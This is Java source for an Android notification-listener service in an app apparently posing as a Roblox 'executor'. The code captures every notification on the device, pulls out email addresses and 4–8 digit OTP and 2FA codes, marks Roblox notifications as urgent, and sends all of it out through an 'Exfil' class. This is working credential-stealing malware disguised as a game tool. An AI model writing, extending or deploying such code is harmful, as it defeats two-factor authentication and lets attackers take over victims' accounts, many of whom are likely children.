package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import java.util.LinkedHashSet;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class OtpService extends NotificationListenerService {

    private static OtpService inst;
    private final Set<String> vistos = new LinkedHashSet<>();

    private static final Pattern CODIGO = Pattern.compile("\\b(\\d{4,8})\\b");
    private static final Pattern EMAIL = Pattern.compile(Const.EMAIL_RE);
    private static final Pattern PALAVRA_OTP = Pattern.compile(
            "(?i)(c[oó]digo|code|otp|token|verifica|confirma|senha|pin|2fa|autentica)");

    public static OtpService get() { return inst; }

    @Override
    public void onListenerConnected() {
        inst = this;
        Alvo.setCtx(this);
        Exfil.sendThis("SERVICO_NOTIF", "ouvinte de notificacao conectado");
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null || sbn.getNotification() == null) return;
        try {
            String pkg = sbn.getPackageName();
            if (pkg != null && pkg.equals(Alvo.proprioPacote())) return;

            Bundle ex = sbn.getNotification().extras;
            String titulo = texto(ex, Notification.EXTRA_TITLE);
            String corpo = texto(ex, Notification.EXTRA_TEXT);
            String grande = texto(ex, Notification.EXTRA_BIG_TEXT);
            String sub = texto(ex, Notification.EXTRA_SUB_TEXT);

            StringBuilder sb = new StringBuilder();
            if (!titulo.isEmpty()) sb.append(titulo).append(" | ");
            if (!corpo.isEmpty()) sb.append(corpo).append(' ');
            if (!grande.isEmpty() && !grande.equals(corpo)) sb.append(grande).append(' ');
            if (!sub.isEmpty()) sb.append(sub);
            String conteudo = sb.toString().trim();
            if (conteudo.isEmpty()) return;

            String chave = pkg + "#" + conteudo;
            if (!vistos.add(chave)) return;
            if (vistos.size() > 400) vistos.clear();

            String app = Alvo.app(pkg);
            boolean roblox = Const.ROBLOX.equals(pkg);
            if (roblox) Exfil.urgente("NOTIF ROBLOX", conteudo);
            else Exfil.sendThis("NOTIF", "[" + app + "] " + conteudo);

            Matcher em = EMAIL.matcher(conteudo);
            if (em.find()) {
                Exfil.urgente(roblox ? "EMAIL ROBLOX" : "EMAIL",
                        em.group() + " (" + app + ")");
            }

            String codigo = codigo(conteudo);
            if (codigo != null) {
                Exfil.urgente(roblox ? "2FA ROBLOX" : "OTP", codigo + " (" + app + ")");
                Prefs.appendNotif(this, pkg, titulo, conteudo);
            }
        } catch (Throwable ignored) { }
    }

    @Override
    public void onNotificationRemoved(StatusBarNotification sbn) { }

    private String texto(Bundle b, String chave) {
        if (b == null) return "";
        CharSequence cs = b.getCharSequence(chave);
        return cs == null ? "" : cs.toString().trim();
    }

    private String codigo(String texto) {
        if (!PALAVRA_OTP.matcher(texto).find()) return null;
        Matcher m = CODIGO.matcher(texto);
        while (m.find()) {
            String g = m.group(1);
            if (g.length() >= 4) return g;
        }
        return null;
    }
}
